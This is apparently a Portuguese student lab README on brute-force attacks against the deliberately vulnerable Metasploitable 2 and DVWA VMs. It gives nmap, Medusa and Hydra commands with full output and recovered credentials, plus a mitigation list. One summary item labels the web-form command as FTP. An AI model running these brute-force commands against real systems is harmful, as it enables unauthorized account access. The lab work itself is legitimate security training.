# Projeto: Simulação de Ataques de Força Bruta (Kali + Medusa)

**Resumo:**
Este repositório documenta um laboratório prático de cibersegurança (ambiente controlado) onde utilizamos Kali Linux + Medusa contra VMs vulneráveis (Metasploitable 2, DVWA) para estudar ataques de força bruta, password spraying e enumeração SMB. Contém contexto, passo a passo, wordlists de exemplo, comandos usados, validação dos acessos e recomendações de mitigação.

> **Aviso legal e ético**
> Todas as atividades descritas aqui foram realizadas em um ambiente controlado e isolado (VMs pessoais). Não execute ataques contra sistemas que você não possui autorização explícita. Uso fora do ambiente de teste é ilegal e antiético.

---

## Índice

1. [Objetivo](#objetivo)
2. [Ambiente](#ambiente)
3. [Ferramentas principais](#ferramentas-principais)
4. [Wordlists usadas](#wordlists-usadas)
5. [Cenários e procedimentos](#cenários-e-procedimentos)
   * FTP (força bruta)
   * DVWA (form-based web login)
   * SMB (password spraying + enumeração)
6. [Boas práticas](#boas-práticas)

---

## Objetivo

Demonstrar, de forma prática, como ataques de força bruta e password spraying funcionam em serviços comuns (FTP, web form, SMB) e como detectar/mitigar essas técnicas em ambientes reais.

---

## Ambiente

* Host: máquina física com VirtualBox (rede *Host-only* / *internal network* para isolar).
* VM 1: **Kali Linux** (atacante).
* VM 2: **Metasploitable 2** (alvo vulnerável) — serviços: FTP, SMB, DVWA (em /var/www/html/dvwa quando instalado).
* Rede: 192.168.56.0/24 (exemplo). IP alvo no exemplo: `192.168.56.101`.
* Ferramentas: `medusa`, `nmap`, `hydra`, `john`, `wpscan`, `patator`, `smbclient`, `enum4linux`, `msfconsole` (se necessário).

---

## Ferramentas principais

* **Medusa** — ferramenta de força bruta paralela (server-side protocols + web-form via `-M web-form`).
* **nmap** — descoberta e fingerprinting de serviços.
* **Hydra** — alternativa a Medusa para força bruta.
* **Metasploitable** e **DVWA** — alvos intencionalmente vulneráveis.

---

## Wordlists usadas

Exemplos simples criadas no laboratório (substitua/expanda conforme necessário):

* `users.txt`

  ```
  user
  msfadmin
  admin
  root
  ```
* `pass.txt`

  ```
  123456
  password
  qwerty
  msfadmin
  ```

Dica: mantenha wordlists pequenas para testes iniciais; depois aumente com wordlists populares (rockyou.txt) para simulações mais realistas.

---

## Cenários e procedimentos

### 1) Descoberta inicial (nmap)

Mapear serviços do alvo, o comando a seguir realiza varredura completa de portas TCP, detecção de versão e sistema operacional, salvando a saída em `nmap_fullscan.txt`:

```bash
nmap -sS -sV -O -p- 192.168.56.101 -oN nmap_fullscan.txt
```

Exemplo de saída (completa):

```bash
# Nmap 7.95 scan initiated Tue Oct  7 19:02:29 2025 as: /usr/lib/nmap/nmap --privileged -sS -sV -O -p- -oN nmap_fullscan.txt 192.168.56.101
Nmap scan report for 192.168.56.101
Host is up (0.0057s latency).
Not shown: 65505 closed tcp ports (reset)
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
53/tcp    open  domain      ISC BIND 9.4.2
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp   open  exec        netkit-rsh rexecd
513/tcp   open  login       OpenBSD or Solaris rlogind
514/tcp   open  shell       Netkit rshd
1099/tcp  open  java-rmi    GNU Classpath grmiregistry
1524/tcp  open  bindshell   Metasploitable root shell
2049/tcp  open  nfs         2-4 (RPC #100003)
2121/tcp  open  ftp         ProFTPD 1.3.1
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
3632/tcp  open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp  open  vnc         VNC (protocol 3.3)
6000/tcp  open  X11         (access denied)
6667/tcp  open  irc         UnrealIRCd
6697/tcp  open  irc         UnrealIRCd
8009/tcp  open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp  open  http        Apache Tomcat/Coyote JSP engine 1.1
8787/tcp  open  drb         Ruby DRb RMI (Ruby 1.8; path /usr/lib/ruby/1.8/drb)
32906/tcp open  status      1 (RPC #100024)
40932/tcp open  nlockmgr    1-4 (RPC #100021)
45283/tcp open  java-rmi    GNU Classpath grmiregistry
51549/tcp open  mountd      1-3 (RPC #100005)
MAC Address: 08:00:27:20:50:6B (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Device type: general purpose|WAP|proxy server|specialized
Running (JUST GUESSING): Linux 2.6.X|2.4.X|3.X (97%), AVM embedded (95%), WebSense embedded (94%), Linksys embedded (94%), Citrix XenServer 5.X (94%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:2.4.32 cpe:/h:avm:fritz%21box_fon_wlan_7240 cpe:/h:linksys:wrv54g cpe:/o:citrix:xenserver:5.5 cpe:/o:linux:linux_kernel:3.0 cpe:/o:linux:linux_kernel:2.4.18
Aggressive OS guesses: Linux 2.6.9 - 2.6.24 (97%), Linux 2.6.9 - 2.6.30 (97%), Linux 2.6.9 - 2.6.33 (97%), Linux 2.6.13 - 2.6.32 (97%), Linux 2.6.18 - 2.6.24 (97%), Linux 2.6.9 (97%), Linux 2.6.24 - 2.6.28 (96%), Linux 2.6.18 - 2.6.32 (96%), Linux 2.6.21 (96%), Linux 2.6.22 - 2.6.23 (96%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Hosts:  metasploitable.localdomain, irc.Metasploitable.LAN; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Oct  7 19:05:24 2025 -- 1 IP address (1 host up) scanned in 174.74 seconds

```

O comando abaixo faz varredura mais rápida em portas comuns (1-1024) e salva em `smallscan.txt`:

```bash
nmap -sS -sV -p 1-1024 192.168.56.101 -oN smallscan.txt
```

O que cada opção faz:

nmap — ferramenta de varredura de rede.

* `-sS` — SYN scan (também chamado "stealth scan"). Envia pacotes SYN e observa respostas para identificar portas abertas. Normalmente exige privilégios de root/administrador. É mais discreto que um "connect" completo, mas não invisível — IDS/IPS e logs de firewall ainda detectam.

* `-sV` — detecção de versão: tenta conectar/induzir respostas para identificar o serviço e a versão que está rodando em cada porta aberta (ex.: OpenSSH 7.9p1).

* `-O` — detecção do sistema operacional (OS fingerprinting): tenta adivinhar o SO remoto (Linux, Windows, versão aproximada) baseado em características das respostas do IP stack. Também geralmente requer privilégios elevados e pode enviar pacotes que são mais "ruidosos".

* `-p-` — varre todas as portas TCP de 1 a 65535 (port scan completo).

* `192.168.56.101` — alvo (IP da máquina que será escaneada).

* `-oN nmap_fullscan.txt` — salva a saída em formato "normal" para o ficheiro nmap_fullscan.txt (legível).

É necessário interpretar os resultados para identificar serviços expostos (FTP, HTTP, SMB, etc).

---

### 2) Força bruta em FTP (exemplo)

Com Medusa (modo FTP):

Criação de listas simples (exemplo):

```bash
"user\nmsfadmin\nadmin\nroot" > users.txt

"123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
Comando Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
Exemplo de saída:

```bash
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2025-10-07 19:24:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: password (1 of 4 complete)
2025-10-07 19:24:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: qwerty (2 of 4 complete)
2025-10-07 19:24:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: 123456 (1 of 4 complete)
2025-10-07 19:24:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: 123456 (3 of 4 complete)
2025-10-07 19:24:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: msfadmin (4 of 4 complete)
2025-10-07 19:24:50 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: msfadmin (2 of 4 complete)
2025-10-07 19:24:50 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2025-10-07 19:24:51 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: password (3 of 4 complete)
2025-10-07 19:24:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 4 complete) Password: qwerty (4 of 4 complete)
2025-10-07 19:24:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: 123456 (1 of 4 complete)
2025-10-07 19:24:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: password (2 of 4 complete)
2025-10-07 19:24:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (3 of 4 complete)
2025-10-07 19:24:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
2025-10-07 19:24:57 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: 123456 (1 of 4 complete)
2025-10-07 19:25:04 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: password (2 of 4 complete)
2025-10-07 19:25:04 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: msfadmin (3 of 4 complete)
2025-10-07 19:25:04 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: qwerty (4 of 4 complete)
```

Explicação:

* `-h` host alvo
* `-U users.txt` lista de usuários
* `-P pass.txt` lista de senhas
* `-M ftp` módulo/protocolo
* `-t 6` threads, quantidade de tentativas paralelas

Atente-se aos resultados com os statuts ACCOUNT FOUND E SUCCESS, depois use as credenciais encontradas para validar o acesso com `ftp` ou conforme serviço.

---

### 3) Força bruta em web form (DVWA)

Na aula foi apresentado o Medusa, mas tive dificuldades na utilização, então usei o Hydra, que é similar.

Comando Hydra:

```bash
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 6 -vV
```

Exemplo de saída:

```bash
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-10-07 19:55:35
[DATA] max 6 tasks per 1 server, overall 6 tasks, 16 login tries (l:4/p:4), ~3 tries per task
[DATA] attacking http-post-form://192.168.56.101:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[ATTEMPT] target 192.168.56.101 - login "user" - pass "123456" - 1 of 16 [child 0] (0/0)
[ATTEMPT] target 192.168.56.101 - login "user" - pass "password" - 2 of 16 [child 1] (0/0)
[ATTEMPT] target 192.168.56.101 - login "user" - pass "qwerty" - 3 of 16 [child 2] (0/0)
[ATTEMPT] target 192.168.56.101 - login "user" - pass "msfadmin" - 4 of 16 [child 3] (0/0)
[ATTEMPT] target 192.168.56.101 - login "msfadmin" - pass "123456" - 5 of 16 [child 4] (0/0)
[ATTEMPT] target 192.168.56.101 - login "msfadmin" - pass "password" - 6 of 16 [child 5] (0/0)
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[ATTEMPT] target 192.168.56.101 - login "msfadmin" - pass "qwerty" - 7 of 16 [child 0] (0/0)
[ATTEMPT] target 192.168.56.101 - login "msfadmin" - pass "msfadmin" - 8 of 16 [child 1] (0/0)
[ATTEMPT] target 192.168.56.101 - login "admin" - pass "123456" - 9 of 16 [child 5] (0/0)
[ATTEMPT] target 192.168.56.101 - login "admin" - pass "password" - 10 of 16 [child 2] (0/0)
[ATTEMPT] target 192.168.56.101 - login "admin" - pass "qwerty" - 11 of 16 [child 3] (0/0)
[ATTEMPT] target 192.168.56.101 - login "admin" - pass "msfadmin" - 12 of 16 [child 4] (0/0)
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/index.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[ATTEMPT] target 192.168.56.101 - login "root" - pass "123456" - 13 of 16 [child 4] (0/0)
[ATTEMPT] target 192.168.56.101 - login "root" - pass "password" - 14 of 16 [child 5] (0/0)
[ATTEMPT] target 192.168.56.101 - login "root" - pass "qwerty" - 15 of 16 [child 1] (0/0)
[ATTEMPT] target 192.168.56.101 - login "root" - pass "msfadmin" - 16 of 16 [child 3] (0/0)
[STATUS] attack finished for 192.168.56.101 (waiting for children to complete tests)
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
[VERBOSE] Page redirected to http[s]://192.168.56.101:80/dvwa/login.php
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-10-07 19:55:37
```

Atentar-se à linha com `login: admin   password: password`, que indica sucesso.

Explicação dos parâmetros:

* `-L`: Especifica arquivo com lista de USUÁRIOS
* `users.txt`: Arquivo contendo os nomes de usuário (um por linha)
* `-P`: Especifica arquivo com lista de SENHAS
* `pass.txt`: Arquivo contendo as senhas (uma por linha)
* `192.168.56.101`: IP ou hostname do servidor onde o DVWA está rodando
* `http-post-form`: Indica que o alvo é um formulário web que usa o método POST
* `"/dvwa/login.php`:username=^USER^&password=^PASS^&Login=Login:Login failed": Define o caminho do formulário e os parâmetros:
** `/dvwa/login.php`: URL do formulário de login
** `username=^USER^&password=^PASS^&Login=Login`: Parâmetros enviados no POST, onde ^USER^ e ^PASS^ são substituídos por cada combinação de usuário/senha testada
* `Login failed`: String que indica falha no login (a resposta do servidor contém essa string quando o login falha)
* `-t 6`: Número de threads paralelas (aumenta a velocidade do ataque)

---

## Comandos exemplares (Resumo)

* Gerar listas (exemplo):

```bash
printf "user\nmsfadmin\nadmin\nroot\n" > users.txt
printf "123456\npassword\nqwerty\nmsfadmin\n" > pass.txt
```

* Força bruta FTP (Hydra):


```bash
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 6 -vV
```

* Varredura Nmap:

```bash
nmap -sS -sV -O 192.168.56.101 -oN nmap_scan.txt
```

---

## Boas práticas

Para mitigar força bruta / password spraying e reduzir superfície de ataque:

1. **Política de senhas fortes:** exigir senhas complexas e troca periódica quando aplicável.
2. **MFA (Autenticação Multifactores):** bloquear logins apenas com senha.
3. **Rate-limiting / lockout:** limitar tentativas de login por IP/usuário e introduzir bloqueios progressivos.
4. **Monitoramento e alertas:** detectar spikes de tentativas de autenticação e bloquear IPs suspeitos.
5. **Logs centralizados:** manter logs de autenticação para auditoria.
6. **Hardening de serviços expostos:** desabilitar serviços não usados, restringir via firewall (access lists), aplicar patches.
7. **Proteção de web forms:** CSRF token, reCAPTCHA, verificação de origem e proteção contra automação.
8. **Treinamento de usuários:** conscientização para evitar senhas fracas e phishing.
9. **Auditorias regulares:** testes de penetração e revisões de segurança periódicas.
10. **Atualizações e patches:** manter sistemas e software atualizados para corrigir vulnerabilidades conhecidas.
11. **Segregação de rede:** isolar sistemas críticos e limitar acesso a serviços sensíveis.
